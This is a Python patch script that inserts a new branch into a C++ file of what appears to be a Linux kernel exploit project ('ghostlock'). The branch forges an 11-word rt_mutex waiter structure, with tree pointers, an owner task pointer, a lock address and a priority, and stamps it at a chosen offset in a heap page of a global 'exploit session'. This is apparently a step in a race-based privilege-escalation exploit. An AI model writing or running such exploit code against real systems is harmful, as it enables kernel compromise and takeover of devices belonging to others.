p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "                } else if (std::getenv(\"GLK_SIGRETURN_FILL_RANGE\") != nullptr) {",
])
assert old in s, "fill-range branch not found"

new = nl.join([
    "                } else if (std::getenv(\"GLK_SIGRETURN_AT\") != nullptr) {",
    "                    /* Place the real 11-word waiter image at vregs index",
    "                     * GLK_SIGRETURN_AT: a hit makes the erase behave (survives),",
    "                     * a miss leaves waiter->lock at zero and faults. */",
    "                    const char *at_env = std::getenv(\"GLK_SIGRETURN_AT\");",
    "                    unsigned long at = 0;",
    "                    if (at_env != nullptr) (void) std::sscanf(at_env, \"%lx\", &at);",
    "                    const uint64_t page =",
    "                            static_cast<uint64_t>(session::g_exploit_session.heap.current.base);",
    "                    const uint64_t lock_addr = page + 0xE00ULL;",
    "                    const uint64_t pat[11] = {",
    "                        1ULL,                            /* tree pc */",
    "                        page + 0xE80ULL,                 /* rb_right = R */",
    "                        0ULL,                            /* rb_left */",
    "                        0ULL,                            /* pi pc */",
    "                        0ULL,                            /* pi right */",
    "                        0ULL,                            /* pi left */",
    "                        static_cast<uint64_t>(",
    "                                session::g_exploit_session.race.owner_task.load()), /* task */",
    "                        lock_addr,                       /* lock */",
    "                        0ULL,                            /* wake prio */",
    "                        139ULL,                          /* deadline/prio */",
    "                        0ULL,                            /* ww_ctx */",
    "                    };",
    "                    for (size_t i = 0; i < 11 && at + i < 64; i++)",
    "                        stamp_words[at + i] = pat[i];",
    "                    pr_info(\"sigreturn at=%lu\\n\", at);",
    "                } else if (std::getenv(\"GLK_SIGRETURN_FILL_RANGE\") != nullptr) {",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_SIGRETURN_AT added")
